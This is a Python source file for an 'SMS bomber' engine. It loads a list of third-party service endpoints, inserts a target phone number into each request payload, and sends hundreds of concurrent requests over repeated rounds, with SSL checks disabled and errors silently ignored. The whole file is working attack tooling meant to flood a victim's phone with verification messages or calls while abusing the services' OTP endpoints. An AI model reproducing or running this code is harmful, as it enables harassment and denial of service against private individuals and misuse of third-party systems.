import asyncio
import json
import aiohttp

class BomberEngine:
    def __init__(self):
        self.services = []
        self.load_services()

    def load_services(self):
        try:
            with open("services.json", "r", encoding="utf-8") as f:
                self.services = json.load(f)
        except:
            self.services = []

    async def send_request(self, session, service, phone, semaphore):
        async with semaphore:
            try:
                payload = service["payload"].replace("{phone}", phone)
                async with session.request(
                    service.get("method", "POST"),
                    service["url"],
                    data=payload,
                    headers=service.get("headers", {}),
                    ssl=False,
                    timeout=5
                ) as resp:
                    pass
            except:
                pass

    async def attack_loop(self, phone, rounds=10):
        semaphore = asyncio.Semaphore(500)
        connector = aiohttp.TCPConnector(limit=0, ssl=False)
        async with aiohttp.ClientSession(connector=connector) as session:
            tasks = []
            for _ in range(rounds):
                for svc in self.services:
                    tasks.append(self.send_request(session, svc, phone, semaphore))
            await asyncio.gather(*tasks, return_exceptions=True)

    def run(self, phone):
        asyncio.run(self.attack_loop(phone))
